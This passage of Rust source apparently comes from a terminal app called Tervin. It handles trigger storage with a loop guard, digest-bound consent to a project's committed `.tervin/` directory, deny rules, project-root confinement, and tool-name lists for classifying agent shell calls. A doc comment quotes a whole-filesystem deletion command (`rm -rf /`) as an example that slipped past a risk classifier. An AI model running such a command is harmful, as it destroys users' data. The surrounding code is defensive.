            return Some(format!(
                "Trigger “{name}” was turned off by the loop guard after it matched."
            ));
        }
        if let Some(read) = &matched.project {
            if self.consent_answers(&read.key) != matched.answers {
                return Some(format!(
                    "Trigger “{name}” comes from a project's .tervin/, and the answer about \
                     that directory changed after it matched."
                ));
            }
            if consent_key(&self.project_root()) != read.key {
                return Some(format!(
                    "Trigger “{name}” comes from a project's .tervin/, and another project \
                     was opened after it matched."
                ));
            }
            return None;
        }
        let triggers = self.triggers();
        let now = triggers
            .compiled
            .trigger_by_id(&matched.trigger.id)
            .filter(|t| t.source == TriggerSource::Global);
        let same = now.is_some_and(|now| match act {
            MatchAct::Run => now.run_commands() == matched.trigger.run_commands(),
            MatchAct::StartThread => now.thread_starts() == matched.trigger.thread_starts(),
        });
        (!same).then(|| {
            format!("Trigger “{name}” was changed, switched off or deleted after it matched.")
        })
    }

    /// Record something the user should be told, once.
    ///
    /// The same sentence twice says nothing the first one did not, and this list is
    /// no longer only written at startup: a config file that keeps failing to parse
    /// produces the identical message on every save until it is fixed.
    pub fn notice(&self, message: impl Into<String>) {
        let message = message.into();
        let mut notices = self.startup_notices.write();
        if !notices.contains(&message) {
            notices.push(message);
        }
    }
}

/// Key controlling automatic shell-integration injection.
pub const INJECTION_KEY: &str = "shell_injection";

/// How long agent history and the audit log are kept, in days.
///
/// A month: long enough to answer "what did I ask about this recently", short enough
/// that a year of transcripts does not accumulate silently. Zero disables pruning.
pub const DEFAULT_RETENTION_DAYS: u32 = 30;

/// The retention window a stored setting names: the default only where none is stored.
pub(crate) fn stored_retention(stored: Option<String>) -> Result<u32, StoreError> {
    let Some(days) = stored else {
        return Ok(DEFAULT_RETENTION_DAYS);
    };
    days.parse().map_err(|_| {
        StoreError::Invalid(format!(
            "the history window `{days}` is not a number of days"
        ))
    })
}

/// Where the retention window is stored.
pub const RETENTION_KEY: &str = "history.retention_days";

/// Which notifications the user has left switched on, read from a store.
///
/// A free function because the two readers hold different things: the application holds
/// an [`AppState`] and `TervinArbiter` — which is where the one notification that is a
/// question gets posted from — holds only the `Store`. Two readers would be two places
/// the fallback is decided, and the fallback is the whole safety argument.
pub fn notification_prefs_in(store: &Store) -> crate::macos::notify::NotificationPrefs {
    store
        .kv_get(NOTIFICATIONS_KEY)
        .ok()
        .flatten()
        .and_then(|raw| serde_json::from_str(&raw).ok())
        .unwrap_or_default()
}

/// Where the four notification switches are stored.
///
/// The settings table rather than `appearance`, which is the workspace's own persisted
/// state and lives in the webview's store. These are read by the host, on a thread with
/// no window in front of it, at the moment it is deciding whether to interrupt somebody
/// — and a preference the decider cannot reach without asking the UI for it is a
/// preference that gets skipped the one time it matters.
pub const NOTIFICATIONS_KEY: &str = "notifications.enabled";

/// Key under which the last opened project is remembered.
pub const LAST_PROJECT_KEY: &str = "last_project_root";

// ------------------------------------------------------------------ triggers

/// Where the user's own trigger set is stored.
///
/// The settings table rather than a fourth file beside `agents.toml`,
/// `terminals.toml` and `mcp.json`. Those three are watched by
/// [`crate::config_watch`] because they are files a person opens in an editor, and a
/// file exists for them so that editing by hand is possible at all. A trigger set is
/// authored in Settings against a sample of real output, so a file would add a second
/// place for the same data to be edited, a watcher to keep it in step, and a parse
/// error to report — for a surface nobody would type into.
///
/// `.global` because a project's own triggers are a different set with a different
/// rule: they arrive with `git clone` and need consent before anything they name can
/// run. This key holds only what the user wrote on this machine.
pub const TRIGGERS_KEY: &str = "triggers.global";

/// Whether the external control socket is served. Settings-table row, `"on"` to serve.
///
/// An absent row is off: the socket is a way for any process running as this user to
/// put text at a prompt, so it exists only after the user has said so, and a fresh
/// profile has said nothing. Everything the row can say beyond `"on"` — `"off"`, a
/// value from a later version this build cannot read — is also off, because the open
/// state is the one that must never be reached by accident.
pub const CTL_KEY: &str = "ctl.enabled";

/// `kv` row: whether this launch is the first on this machine. `loadAppearance` reads it.
const FIRST_RUN_KEY: &str = "firstRun";

/// Who the external control surface answers (spec 040 Part A): `same-user` for any program
/// running as this user, and anything else, an absent row included, for only programs started
/// in one of Tervin's panes. Read on every request, so the narrow mode is what a failed read
/// gives too. See [`crate::ctl::Mode`].
pub const ACCESS_MODE_KEY: &str = "ctl.mode";

/// One trigger match that asked to run something, as [`AppState::match_refusal`] checks it.
#[derive(Debug, Clone, PartialEq)]
pub struct MatchedTrigger {
    /// The trigger that matched, as it was in the set that matched.
    pub trigger: Arc<Trigger>,
    /// The project it was read from, for a project's own trigger.
    pub project: Option<ProjectRead>,
    /// [`AppState::consent_answers`] for that project, read before its answer was.
    pub answers: u64,
}

/// What [`AppState::guard_dispatch`] answers.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum LoopGuard {
    /// Carry it out.
    Pass,
    /// Tripped earlier: carry nothing out.
    Held,
    /// Tripped by this dispatch, which is not carried out, at `at`; the sentence to say.
    Tripped {
        at: tervin_core::Timestamp,
        sentence: String,
    },
}

fn guard_key(trigger: &Trigger, project: Option<&ProjectRead>) -> GuardKey {
    let project = project.filter(|_| trigger.source == TriggerSource::Project);
    (project.map(|read| read.key.clone()), trigger.id.clone())
}

/// What a trigger the loop guard turned off at `at` says, in one wording wherever it is said.
pub fn loop_guard_sentence(trigger: &Trigger, at: tervin_core::Timestamp) -> String {
    block_engine::TriggerProblem {
        id: trigger.id.clone(),
        name: trigger.name.clone(),
        source: trigger.source,
        trouble: block_engine::trigger::TriggerTrouble::LoopGuard { at },
    }
    .sentence()
}

/// A trigger as the loop guard counts it: a project's by the project, because every
/// project's first trigger has the same id (#491).
type GuardKey = (Option<String>, String);

#[derive(Default)]
struct GuardCount {
    recent: std::collections::VecDeque<Instant>,
    tripped: bool,
}

/// What a match is asking to do, for [`AppState::match_refusal`].
#[derive(Debug, Clone, Copy)]
pub enum MatchAct {
    Run,
    StartThread,
}

/// The trigger set in force: what compiled, and what did not.
///
/// Both halves behind one lock and swapped together, because they are one answer. A
/// panel that read the compiled set from here and recompiled the stored set for itself
/// to find the problems could show a trigger as running that is not — and the
/// discrepancy would appear exactly when a pattern stopped compiling, which is the case
/// the report exists for.
pub struct ActiveTriggers {
    /// What a pane's scanner matches against.
    ///
    /// An `Arc` because every open pane's [`BlockBuilder`] holds this same set while it
    /// scans, and one compiled `RegexSet` per pane would be both the memory and the
    /// question "which of them is running" multiplied by however many panes are open.
    pub compiled: Arc<CompiledTriggers>,
    /// Every trigger the set holds that is not in `compiled`, and why. Enabled and
    /// broken, not switched off: a trigger the user turned off is absent from both.
    pub problems: Vec<TriggerProblem>,
}

/// The stored trigger set, and the sentence to say when it could not be read.
///
/// A stored value that does not parse yields an empty set and a reason rather than an
/// error, for the reason `agents.toml` does: a database written by a later version, or
/// truncated, must not stop Tervin from opening. It must also not be reported as "you
/// have no triggers" — which is why the reason comes back rather than being logged.
///
/// A read the database refused is the error, and not an empty set: the set is still
/// there, and a panel that drew none would save none over it (#473).
pub fn read_triggers(store: &Store) -> Result<(Vec<Trigger>, Option<String>), StoreError> {
    read_triggers_at(store).map(|(triggers, unreadable, _)| (triggers, unreadable))
}

/// [`read_triggers`], and the revision of the value it read, for
/// [`AppState::save_triggers_over`]. One read, so the set and its revision are one value's.
pub fn read_triggers_at(
    store: &Store,
) -> Result<(Vec<Trigger>, Option<String>, String), StoreError> {
    let raw = store.kv_get(TRIGGERS_KEY)?;
    let revision = trigger_revision(raw.as_deref());
    let Some(raw) = raw else {
        return Ok((Vec::new(), None, revision));
    };
    Ok(match serde_json::from_str::<Vec<Trigger>>(&raw) {
        Ok(triggers) => (triggers, None, revision),
        Err(e) => (
            Vec::new(),
            // Says what will happen to the unreadable value, because the next save
            // overwrites it.
            Some(format!(
                "Your saved triggers could not be read: {e}. Any running are the ones \
                 read before it. Saving in Settings replaces the stored set, and keeps a copy of it in \
                 Tervin's database."
            )),
            revision,
        ),
    })
}

/// How often the stored trigger set is read for another process's save.
///
/// A trigger deleted in another Tervin stops here within this, and it costs one read of one
/// key; it is not read when a trigger fires, which would widen the gap between a check and
/// the write it guards (specs/fix-security-7/plan.md).
const FOLLOW_TRIGGERS_EVERY: Duration = Duration::from_secs(2);

/// Read the stored trigger set, and the answer about the project's, every
/// [`FOLLOW_TRIGGERS_EVERY`] for as long as `state` lives.
fn follow_stored_triggers(state: std::sync::Weak<AppState>) -> std::io::Result<()> {
    std::thread::Builder::new()
        .name("tervin-triggers".into())
        .spawn(move || loop {
            std::thread::sleep(FOLLOW_TRIGGERS_EVERY);
            let Some(state) = state.upgrade() else { return };
            state.follow_stored_triggers();
            state.follow_approved_triggers();
        })
        .map(drop)
}

/// Which stored value a trigger set was read from.
pub fn trigger_revision(raw: Option<&str>) -> String {
    raw.map_or_else(
        || "absent".to_string(),
        crate::handoff_snapshots::sha256_hex,
    )
}

/// Copy a stored set that cannot be decoded to a key of its own, before it is replaced: it may
/// be the only one, and written by a later version (#494).
fn keep_unreadable(store: &Store, raw: Option<&str>) -> Result<(), StoreError> {
    if let Some(raw) = raw.filter(|raw| serde_json::from_str::<Vec<Trigger>>(raw).is_err()) {
        let at = tervin_core::now().to_rfc3339();
        store.kv_set(&format!("{TRIGGERS_KEY}.unreadable.{at}"), raw)?;
    }
    Ok(())
}

/// Store a trigger set, replacing whatever was there.
///
/// The whole set at once rather than a row per trigger: it is read as a whole, ordered
/// as the user ordered it, and small enough that rewriting it costs less than keeping
/// two representations in step would.
///
/// A set that is there and cannot be decoded is copied to a key of its own first: it may be
/// the only one, and written by a later version (#494).
///
/// Answers the revision it stored.
pub fn write_triggers(store: &Store, triggers: &[Trigger]) -> Result<String, StoreError> {
    let json = serde_json::to_string(triggers)?;
    let stored = store.kv_get(TRIGGERS_KEY).ok().flatten();
    keep_unreadable(store, stored.as_deref())?;
    store.kv_set(TRIGGERS_KEY, &json)?;
    Ok(trigger_revision(Some(&json)))
}

/// Compile the user's own triggers and the project's as one set.
///
/// One set rather than two, because the cost of matching is one `RegexSet` pass per line
/// and a second set would be a second pass over every line of every pane — paid by
/// everybody, for a file most projects do not have.
///
/// The user's own go first, and the order is the whole of what it decides: the compiled
/// cap is reached in this order, so a `.tervin/` holding fifty triggers cannot push the
/// ones its reader wrote out of force. The ones that do not fit are named as over the
/// cap, as they are in either set.
fn compile_composed(
    global: &[Trigger],
    project: &[Trigger],
    read: Option<ProjectRead>,
) -> (CompiledTriggers, Vec<TriggerProblem>) {
    let both: Vec<Trigger> = global.iter().chain(project).cloned().collect();
    let (mut compiled, problems) = CompiledTriggers::compile(&both);
    compiled.project = read;
    (compiled, problems)
}

/// The project a set of its triggers was read from, as the answer about it is stored.
fn project_read(root: &Path, digest: String) -> ProjectRead {
    ProjectRead {
        key: consent_key(root),
        digest,
    }
}

// ------------------------------------------------- consent to a `.tervin/`

/// Prefix for one project's answer about its `.tervin/`, followed by the project root.
///
/// Per project rather than global. A `.tervin/` is committed, so it arrives with
/// `git clone` from whoever wrote it; an answer given about one repository says nothing
/// about the next one, and a single "yes, use committed workflows" setting would turn
/// one decision into a standing grant over every repository the user ever opens.
pub const WORKSPACE_CONSENT_PREFIX: &str = "workspace_dir.consent:";

/// The `kv` key a rule a person added is stored under, before its id, and the one a built-in
/// rule's switch is stored under, before the built-in rule's id (spec 006). One row a rule, so
/// two Tervins never overwrite each other's, and the id is all of the key after the prefix, so
/// removing a rule can only ever remove the row it was loaded from.
pub const USER_RULE_PREFIX: &str = "rules.user:";
pub const RULE_SWITCH_PREFIX: &str = "rules.switch:";

/// The rules in force at launch: the built-in ones, switched as the person left them, and the
/// deny rules they added. A row that is not one Settings could have written is said in
/// `notices` and left out, with the rest still read.
fn stored_rules(store: &Store, notices: &mut Vec<String>) -> Vec<rules_engine::PolicyRule> {
    let mut rules = rules_engine::default_rules();
    let mut read = |prefix: &str| {
        store.kv_under(prefix).unwrap_or_else(|e| {
            notices.push(format!("Could not read the rules saved in Settings: {e}."));
            Vec::new()
        })
    };
    let switches = read(RULE_SWITCH_PREFIX);
    let added = read(USER_RULE_PREFIX);

    for row in switches {
        let set = row.as_ref().ok().and_then(|(key, value)| {
            let id = key.strip_prefix(RULE_SWITCH_PREFIX)?;
            let rule = rules
                .iter_mut()
                .find(|r| r.id == id && r.can_be_switched())?;
            rule.enabled = match value.as_str() {
                "on" => true,
                "off" => false,
                _ => return None,
            };
            Some(())
        });
        if set.is_none() {
            notices.push(format!(
                "A saved rule switch could not be read, so that rule is as Tervin ships it: {}.",
                row.map_or_else(|key| key, |(key, _)| key)
            ));
        }
    }
    for row in added {
        let rule = row.as_ref().ok().and_then(|(key, value)| {
            let id = key.strip_prefix(USER_RULE_PREFIX)?;
            let rule: rules_engine::PolicyRule = serde_json::from_str(value).ok()?;
            (rule.id == id
                && rule.enabled
                && rule.source == rules_engine::RuleSource::User
                // A row scoped to a project or named as a project's rule is not one the
                // window wrote, so it is not read back as the person's (#101).
                && rule.within.is_none()
                && !id.starts_with(crate::project_rules::ID_PREFIX)
                && crate::commands::rule_refusal(&rule).is_none())
            .then_some(rule)
        });
        match rule {
            Some(rule) => rules.push(rule),
            None => notices.push(format!(
                "A saved rule could not be read, so it denies nothing: {}.",
                row.map_or_else(|key| key, |(key, _)| key)
            )),
        }
    }
    rules
}

/// Read the rules saved in Settings again and put in force each deny and ask another Tervin saved
/// since, or say which could not be read (#911).
///
/// Only ever adds. Taking a rule out, or an allow in, is for a person's press in this window, so
/// what another Tervin removed or allowed is met at the next start and not before.
pub fn read_rules_again(store: &Store, rules: &RulesEngine) -> Result<(), String> {
    let mut problems = Vec::new();
    let stored = stored_rules(store, &mut problems);
    if !problems.is_empty() {
        return Err(problems.join(" "));
    }
    let held = rules.rules();
    for rule in stored {
        if rule.enabled && rule.effect != rules_engine::Effect::Allow && !held.contains(&rule) {
            rules.add_rule(rule);
        }
    }
    Ok(())
}

/// What the user has said about this project's `.tervin/`, if anything.
///
/// There is no `Declined` variant, and that is deliberate: a withdrawal deletes the
/// record, so "never asked" and "asked and taken back" lead to the same place — nothing
/// is enabled and the question is open. A stored "no" would have to be cleared by the
/// same click that a missing record already handles.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(tag = "state", rename_all = "snake_case")]
pub enum Consent {
    /// No answer stands for this project. Nothing in `.tervin/` is enabled.
    Unasked,
    /// Given, for the contents that are there now.
    Given {
        /// When, RFC 3339, so a panel can say how old the decision is.
        at: String,
    },
    /// Given earlier, for different bytes than the ones on screen.
    ///
    /// Not consent to what is there now, and treated exactly like [`Consent::Unasked`]
    /// by anything that would act on it — but it reads differently to the user, who is
    /// being asked a second time about a directory they have already approved once and
    /// deserves to be told why.
    Stale {
        /// When the earlier answer was given.
        at: String,
    },
}

/// What stands for a set of the project's triggers: the answer about its `.tervin/`, and
/// whether it is about the files that set was read from.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(tag = "state", rename_all = "snake_case")]
pub enum TriggerConsent {
    /// As [`Consent::Unasked`].
    Unasked,
    /// Given, for the files that are there now and that the set was read from.
    Given { at: String },
    /// As [`Consent::Stale`]. `was_approved` is whether the set in force is the one the answer
    /// covered: a file nobody approved must not hold a pane against the user's own triggers.
    Stale { at: String, was_approved: bool },
    /// Given for the files that are there now, and the set was read from others (#444).
    OtherFiles { at: String },
}

/// One project's stored answer.
#[derive(Debug, serde::Serialize, serde::Deserialize)]
struct ConsentRecord {
    /// The `Workspace::digest` the answer was given against.
    digest: String,
    at: String,
    /// Makes each answer's record its own, for a Tervin before the revision, whose grants
    /// compare whole records (#493). Absent from one written before it.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    answer: String,
}

/// The key one project's answer is stored under.
///
/// Canonicalised, because `~/src/thing` and a symlink pointing at it are one directory
/// and being asked twice for one `.tervin/` is indistinguishable from a bug. A path that
/// cannot be resolved — deleted, or not readable — is keyed as written, which can only
/// cost an extra question.
///
/// A root that is not UTF-8 is keyed by its raw bytes in hex under a prefix of its own, never
/// by `display`, which writes U+FFFD for each byte it cannot spell: a root holding a literal
/// U+FFFD then shared the key, and one consent stood for both (#289). A UTF-8 root keeps the
/// key it always had, so an answer already recorded still stands.
pub fn consent_key(project_root: &Path) -> String {
    use std::os::unix::ffi::OsStrExt;
    let root = std::fs::canonicalize(project_root).unwrap_or_else(|_| project_root.to_path_buf());
    match root.to_str() {
        Some(text) => format!("{WORKSPACE_CONSENT_PREFIX}{text}"),
        None => format!(
            "{WORKSPACE_CONSENT_BYTES_PREFIX}{}",
            root.as_os_str()
                .as_bytes()
                .iter()
                .map(|b| format!("{b:02x}"))
                .collect::<String>()
        ),
    }
}

/// Whether `key` is one [`consent_key`] makes.
pub fn is_consent_key(key: &str) -> bool {
    key.starts_with(WORKSPACE_CONSENT_PREFIX) || key.starts_with(WORKSPACE_CONSENT_BYTES_PREFIX)
}

/// [`WORKSPACE_CONSENT_PREFIX`] for a root that is not UTF-8, followed by its bytes in hex.
/// A prefix of its own, so no UTF-8 root's key can be spelled the same.
pub(crate) const WORKSPACE_CONSENT_BYTES_PREFIX: &str = "workspace_dir.consent_bytes:";

/// What stands for `project_root`, given the digest of what is there now.
///
/// A record that cannot be read back — written by a later version, or corrupted — is
/// [`Consent::Unasked`] rather than an error. The direction is the safe one: the worst
/// case is asking a question that has already been answered, and the alternative is
/// treating bytes nobody vouched for as approved.
pub fn read_consent(store: &Store, project_root: &Path, digest: &str) -> Consent {
    consent_at(store, &consent_key(project_root), digest)
}

/// [`read_consent`], for the answer stored under `key`.
pub fn consent_at(store: &Store, key: &str, digest: &str) -> Consent {
    consent_in(stored_answer(store, key).as_deref(), digest)
}

/// The digest the answer under `key` was given for, current or not.
pub(crate) fn consented_digest(store: &Store, key: &str) -> Option<String> {
    let record: ConsentRecord = serde_json::from_str(&stored_answer(store, key)?).ok()?;
    Some(record.digest)
}

/// The answer stored under `key` as it is written. `None` where there is none, or none that
/// can be read.
fn stored_answer(store: &Store, key: &str) -> Option<String> {
    store.kv_get(key).ok().flatten()
}

/// What `stored`, as [`Store::consent_read`] read it, stands for, given the digest of what is
/// there now. A withdrawal reads as no answer.
pub fn consent_in(stored: Option<&str>, digest: &str) -> Consent {
    let Some(raw) = stored else {
        return Consent::Unasked;
    };
    let Ok(record) = serde_json::from_str::<ConsentRecord>(raw) else {
        return Consent::Unasked;
    };
    if record.digest == digest {
        Consent::Given { at: record.at }
    } else {
        Consent::Stale { at: record.at }
    }
}

/// Record that the user agreed to exactly these contents.
///
/// The digest is stored beside the answer rather than the answer alone. That is the
/// whole mechanism: consent is to the commands that were on screen, so a pull that
/// rewrites a workflow leaves a record that no longer matches and the question is asked
/// again instead of being inherited by text nobody read.
pub fn record_consent(
    store: &Store,
    project_root: &Path,
    digest: &str,
) -> Result<Consent, block_engine::StoreError> {
    record_consent_at(store, &consent_key(project_root), digest)
}

/// [`record_consent`], for the answer stored under `key`.
pub fn record_consent_at(
    store: &Store,
    key: &str,
    digest: &str,
) -> Result<Consent, block_engine::StoreError> {
    let (at, json) = consent_record(digest);
    store.kv_set(key, &json)?;
    Ok(Consent::Given { at })
}

/// Give the answer under `key` anew, for the files it is about already, and say whether it still
/// stood: nothing is written where another Tervin replaced it or took it back since it was read.
pub(crate) fn renew_consent(store: &Store, key: &str) -> Result<bool, block_engine::StoreError> {
    let was = store.kv_get(key)?;
    let read = was
        .as_deref()
        .and_then(|text| serde_json::from_str::<ConsentRecord>(text).ok());
    match read {
        Some(record) => store.kv_swap(key, was.as_deref(), &consent_record(&record.digest).1),
        None => Ok(false),
    }
}

/// An answer given now, as it is stored, and when that is.
fn consent_record(digest: &str) -> (String, String) {
    let at = tervin_core::now().to_rfc3339();
    let record = ConsentRecord {
        digest: digest.to_string(),
        at: at.clone(),
        answer: uuid::Uuid::new_v4().to_string(),
    };
    // Cannot fail: three owned `String`s.
    (at, serde_json::to_string(&record).unwrap_or_default())
}

/// [`record_consent`] under `key`, or `None` and nothing recorded where the answer has been
/// given or taken back since `revision`, the one the listing the grant was pressed under was
/// read at: another window's answer since is the later one, and stands (#290, #493). A grant
/// of these files already stored there stands as it is.
pub fn grant_consent(
    store: &Store,
    key: &str,
    digest: &str,
    revision: i64,
) -> Result<Option<Consent>, block_engine::StoreError> {
    let (at, json) = consent_record(digest);
    if store.consent_grant(key, revision, &json)? {
        return Ok(Some(Consent::Given { at }));
    }
    Ok(match consent_at(store, key, digest) {
        given @ Consent::Given { .. } => Some(given),
        _ => None,
    })
}

/// Take back the answer stored under `key`, leaving the question open.
///
/// Compared with nothing, so it is never refused for being older than what is stored.
pub fn withdraw_consent(store: &Store, key: &str) -> Result<Consent, block_engine::StoreError> {
    store.consent_withdraw(key)?;
    Ok(Consent::Unasked)
}

/// [`withdraw_consent`] for `project_root`.
pub fn forget_consent(
    store: &Store,
    project_root: &Path,
) -> Result<Consent, block_engine::StoreError> {
    withdraw_consent(store, &consent_key(project_root))
}

/// How long [`AppState::project_consent`] reuses an answer before reading `.tervin/`
/// again.
///
/// The answer is a comparison against a fingerprint of every file in the directory, so
/// a fresh one costs a walk of it — and it is asked where a match is handled. A
/// committed trigger on `warning:` against a build printing a thousand of them would
/// otherwise be a thousand walks a second.
///
/// One second, which is short enough that a `git pull` landing mid-build turns a
/// project trigger's command off while that build is still running, and long enough
/// that a burst of matches costs one walk between them.
pub const PROJECT_CONSENT_TTL: Duration = Duration::from_secs(1);

/// What stands for `project_root` right now, reading the directory to find out.
///
/// Separate from [`AppState::project_consent`], which is this with a one-second memory
/// on it: the claim worth testing is that this reads the bytes that are there rather
/// than the ones that were there when anything was loaded.
pub fn project_consent(store: &Store, project_root: &Path) -> Consent {
    let found = block_engine::workspace_dir::discover(project_root);
    read_consent(store, project_root, &found.digest)
}

/// Where a new workspace points when the user has not chosen a project.
///
/// The process working directory is the obvious answer and the wrong one: a GUI
/// application launched from Finder or the Dock inherits `/`, which is not a
/// project and not somewhere anyone wants a shell. So the cwd is used only when it
/// is plausibly a project, and the home directory is the fallback.
/// The project a directory belongs to, rather than the directory itself.
///
/// A working directory is not a project. Launched from `crates/tervin-app`, the
/// bare cwd roots Tervin at one crate: the file index holds that crate's files and
/// nothing else, so `@docs/` matches nothing because `docs/` is two levels up, and
/// an agent started there cannot see the repository it is supposed to be working
/// on. That is not a hypothetical — it is what `tauri dev` does, because it runs
/// the binary from the Tauri crate's own directory whatever the user typed.
///
/// So this walks up to the outermost enclosing repository. Outermost rather than
/// nearest, because a submodule or a nested package inside a repo is still part of
/// that repo, and someone who wants the narrower scope can say so; someone who
/// wanted the whole repo and silently got one crate has no way to even notice.
///
/// Never above the home directory. Rooting at `~` means indexing the account.
pub(crate) fn enclosing_project(
    start: &std::path::Path,
    home: Option<&std::path::Path>,
) -> Option<PathBuf> {
    // Markers that mean "a repository starts here", as opposed to the many that
    // only mean "a package lives here" and appear at every level of a workspace.
    const VCS: [&str; 3] = [".git", ".hg", ".jj"];

    let mut outermost = None;
    for dir in start.ancestors() {
        if home.is_some_and(|h| dir == h) || dir.parent().is_none() {
            break;
        }
        if VCS.iter().any(|marker| dir.join(marker).exists()) {
            outermost = Some(dir.to_path_buf());
        }
    }
    outermost
}

/// Whether `path` is `root`, or lies under it.
///
/// Both sides are canonicalised where they can be, because the two are reached by
/// different routes: `paths::worktrees_dir()` is composed from the account's data
/// directory, while a pane's working directory comes back from the shell that is
/// sitting in it. On macOS `/var` is a symlink to `/private/var`, so comparing the
/// strings answers "no" for a path that is literally inside. A side that cannot be
/// canonicalised is compared as written, which is the right answer for
/// `worktrees_dir()` before any Thread has ever run.
fn is_within(path: &Path, root: &Path) -> bool {
    fn real(p: &Path) -> PathBuf {
        p.canonicalize().unwrap_or_else(|_| p.to_path_buf())
    }
    real(path).starts_with(real(root))
}

/// Whether a working directory says nothing about which project to open.
///
/// `/` is nobody's project. The home directory is refused because `cd ~` is how a
/// person gets out of the way, not how they ask for their whole account to be
/// indexed — and the refusal has to cover every directory *above* home as well,
/// because `cd ..` from there is one keystroke and lands at `/Users`. That is a
/// superset of the account the home refusal exists to protect: `project_root` is the
/// boundary `confined_to_project` compares against, so rooting there widens every
/// filesystem question the webview can ask to every account on the machine, and
/// points the file index at the same tree.
///
/// So the test is the whole ancestry rather than the two paths `/` and `$HOME`, which
/// is what leaves nothing between them to slip through. `is_within(home, cwd)` is true
/// exactly when `cwd` is home or contains it; a sibling of home is untouched, because
/// `Path::starts_with` compares components rather than characters.
///
/// One implementation for both the launch answer and the follow answer. They were two
/// copies of the same pair of refusals, and this is the direction they were free to
/// drift in: a launch cwd of `/Users` is improbable, a `cd ..` is one keystroke, and
/// only one of the two was ever reached without a person doing anything.
pub(crate) fn carries_no_intent(cwd: &Path, home: Option<&Path>) -> bool {
    cwd.parent().is_none() || home.is_some_and(|h| is_within(h, cwd))
}

/// The project a pane's working directory belongs to, or `None` to stay where the
/// window already is.
///
/// The decision is the owner's and is not a question for this function: **the project
/// root follows the focused pane's cwd**. A root fixed at launch was rejected because
/// it keeps the pane footer and the project tag disagreeing by design, and that
/// disagreement is what let a Thread edit `~/Projects/tervin` while the footer read
/// `tervin-testbed`. What this function adds are the three things that decision does
/// not license.
///
/// **The enclosing repository, never the literal cwd.** `cd src/` inside a project
/// must not re-root the window at `src/`. It is [`enclosing_project`] that answers
/// that — the same walk [`default_project_root`] uses at launch — so choosing a
/// project and following one cannot give different answers about the same directory.
///
/// **A cwd at or above the home directory carries no intent.** [`carries_no_intent`]
/// is the whole of that refusal and is shared with [`default_project_root`], so
/// following cannot reach a root launching would have declined.
///
/// **A Thread's own checkout is not a project to follow into.** `worktrees` is
/// `paths::worktrees_dir()` together with every live entry of [`AppState::worktrees`],
/// and a cwd under any of them is refused. Those directories are outside the project
/// on purpose, and that registry is the only thing that widens the project
/// confinement — so re-rooting the window there would hand the window's confinement to
/// a directory Tervin cut for an agent.
pub(crate) fn project_root_for(
    cwd: &Path,
    home: Option<&Path>,
    worktrees: &[PathBuf],
) -> Option<PathBuf> {
    if carries_no_intent(cwd, home) {
        return None;
    }
    if worktrees.iter().any(|root| is_within(cwd, root)) {
        return None;
    }

    let root = enclosing_project(cwd, home).unwrap_or_else(|| cwd.to_path_buf());
    // A directory that is not there is not a project. A pane whose cwd was removed
    // under it keeps the root where it is, rather than pointing the file index and
    // every confinement check at nothing.
    root.is_dir().then_some(root)
}

fn default_project_root() -> PathBuf {
    let home = dirs::home_dir();

    if let Ok(cwd) = std::env::current_dir() {
        // A cwd at or above the home directory carries no intent; anything else means
        // Tervin was launched from a directory on purpose. The same refusal
        // `project_root_for` makes when a pane walks into one, and deliberately the
        // same function: launching and following must not be able to reach a root the
        // other would have declined.
        if !carries_no_intent(&cwd, home.as_deref()) {
            return enclosing_project(&cwd, home.as_deref()).unwrap_or(cwd);
        }
    }

    // Prefer a directory that is plausibly full of projects over the home directory
    // itself. Rooting at `~` means indexing the whole account: slow, mostly
    // irrelevant, and on macOS it walks into folders the system guards — which asks
    // the user for access to their music and photos, from a terminal. The file index
    // refuses to descend into those regardless, but starting somewhere sensible is
    // the better half of the fix.
    if let Some(home) = &home {
        for name in [
            "Projects",
            "projects",
            "Code",
            "code",
            "src",
            "dev",
            "Developer",
        ] {
            let candidate = home.join(name);
            if candidate.is_dir() {
                return candidate;
            }
        }
    }

    home.unwrap_or_else(|| PathBuf::from("/"))
}

/// Tool names that mean "run this shell command", across every adapter.
///
/// `Bash` is Claude Code's. `execute` is what the ACP adapter passes on both of the
/// routes an ACP agent can ask to run something — `terminal/create`, and a
/// `session/request_permission` whose tool call carries a command line
/// (crates/agent-runtime/src/acp/mod.rs). The adapter *derives* that name on the
/// second route rather than forwarding the agent's own `kind`, because ACP makes
/// `kind` optional and `delete`, `move` and `other` are all legal labels for a call
/// that runs a command; the reasoning is at `handle_permission`.
///
/// Naming them here is not tidiness. Anything not on this list is rendered as
/// `{tool} {json}` and handed to the classifier in that form, and the classifier
/// reads `execute {"command":"rm -rf /"}` as **Low risk** — the program is
/// `execute`, and no `rm` is ever seen. Every command an ACP agent asked Tervin to
/// run therefore passed the gate, while the timeline beside it showed the High-risk
/// assessment the adapter had computed from the command itself. That is the failing
/// open this list closes.
///
/// `shell` is Codex's: the app-server adapter asks about every command Codex wants to run
/// outside its sandbox under that name, with the whole command line as `command`, so the
/// sheet shows and the classifier reads the command rather than a summary of its JSON.
const SHELL_TOOLS: [&str; 3] = ["Bash", "execute", "shell"];

/// Claude Code's tools that write the one file they name.
const CLAUDE_FILE_WRITES: [&str; 4] = ["Write", "Edit", "MultiEdit", "NotebookEdit"];

/// The file a Claude Code file tool names, from whichever field it is under, or `None` when it
/// names none, an empty one, or two that differ: which file it acts on cannot then be told (#608).
fn named_file(input: &serde_json::Value) -> Option<&str> {
    let mut named = ["file_path", "notebook_path", "path"]
        .into_iter()
        .filter_map(|key| input.get(key).and_then(serde_json::Value::as_str));
    let first = named.next().filter(|first| !first.is_empty())?;
    named.all(|other| other == first).then_some(first)
}

/// Claude Code's own tools that change nothing outside its conversation, for a Role's
/// permission level. Claude Code's alone: an ACP agent names its tools as it likes, so its
/// word that one reads is not evidence. A name missing here is held, never let through.
const CLAUDE_TOOLS_THAT_READ: [&str; 17] = [
    "Read",
    "Grep",
    "Glob",
    "LS",
    "NotebookRead",
    "BashOutput",
    "ToolSearch",
    "AskUserQuestion",
    "EnterPlanMode",
    "ExitPlanMode",
    "TodoRead",
    "TodoWrite",
    "TaskCreate",
    "TaskGet",
    "TaskList",
    "TaskOutput",
    "TaskUpdate",
];

fn is_shell_tool(tool_name: &str) -> bool {
    SHELL_TOOLS.contains(&tool_name)
}

/// The command line a tool call is asking to run, when it is asking to run one.
///
/// Keyed on the tool name rather than on the presence of a `command` field: a tool
/// Tervin has never heard of may well carry one meaning something else entirely,
/// and classifying an arbitrary string as a shell command would report a risk level
/// about a command that does not exist.
